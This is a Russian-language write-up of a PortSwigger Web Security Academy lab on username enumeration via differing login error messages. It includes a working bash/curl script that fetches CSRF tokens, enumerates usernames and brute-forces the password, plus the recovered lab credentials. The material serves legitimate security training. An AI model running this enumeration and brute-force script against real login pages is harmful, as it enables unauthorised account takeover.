# Authentication — Username Enumeration via Different Responses

**Platform:** PortSwigger WSA | **Category:** Web / Authentication | **Difficulty:** Apprentice | **Date:** 2026-05-16 | **Status:** ✅

---

## Target
- **Host:** `0a84006003cf8f0d80e4b78900e30050.web-security-academy.net`
- **Уязвимость:** Username enumeration через разные сообщения об ошибке на `/login`

---

## Суть

Форма логина возвращает разные сообщения в зависимости от того, существует ли username:
- Несуществующий username → `Invalid username`
- Верный username, неверный пароль → `Incorrect password`

Это позволяет сначала перебором найти валидный username, затем — пароль к нему.

---

## Разведка

- Эндпоинт: `POST /login` с параметрами `username`, `password`, `csrf`
- Тест с рандомным username: ответ содержит `Invalid username`
- Тест с валидным username: ответ содержит `Incorrect password`

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/login` | POST | Форма входа, уязвимый параметр `username` |

---

## Эксплуатация

### Шаги
1. Перебрали 101 username из wordlist PortSwigger — нашли `atlas` (ответ изменился с `Invalid username` на `Incorrect password`)
2. Перебрали 100 паролей для `atlas` — нашли `112233`
3. Залогинились, лаб засчитан

### Пейлоад (bash-скрипт)
```bash
LAB="https://<lab>.web-security-academy.net"

# Шаг 1: Энумерация username
while IFS= read -r username; do
  CSRF=$(curl -s -c /tmp/c.txt "$LAB/login" | grep -oP '(?<=name="csrf" value=")[^"]+')
  RESP=$(curl -s -c /tmp/c.txt -b /tmp/c.txt -X POST "$LAB/login" \
    -d "username=${username}&password=wrongpass&csrf=${CSRF}")
  if ! echo "$RESP" | grep -q "Invalid username"; then
    echo "VALID USER: $username"; break
  fi
done < usernames.txt

# Шаг 2: Брутфорс пароля
while IFS= read -r pass; do
  CSRF=$(curl -s -c /tmp/c.txt "$LAB/login" | grep -oP '(?<=name="csrf" value=")[^"]+')
  RESP=$(curl -s -c /tmp/c.txt -b /tmp/c.txt -X POST "$LAB/login" \
    -d "username=atlas&password=${pass}&csrf=${CSRF}" -L)
  if echo "$RESP" | grep -q "Log out"; then
    echo "PASSWORD: $pass"; break
  fi
done < passwords.txt
```

---

## Лут

| Что      | Значение |
| -------- | -------- |
| Username | `atlas`  |
| Password | `112233` |

---

## Вывод

- Разные сообщения об ошибке (`Invalid username` vs `Incorrect password`) — классический oracle для энумерации
- CSRF токен обновляется на каждый GET `/login` — получать перед каждым POST
- Wordlists: `portswigger.net/web-security/authentication/auth-lab-usernames` и `auth-lab-passwords`

---

## Пейлоады на будущее

```bash
# Проверка oracle: разные ответы на username
curl -s -X POST /login -d "username=TEST&password=x&csrf=TOKEN" | grep -i "invalid\|incorrect"

# Wordlists PortSwigger (101 users / 100 passwords)
# https://portswigger.net/web-security/authentication/auth-lab-usernames
# https://portswigger.net/web-security/authentication/auth-lab-passwords
```

---

## References
- https://portswigger.net/web-security/authentication/password-based
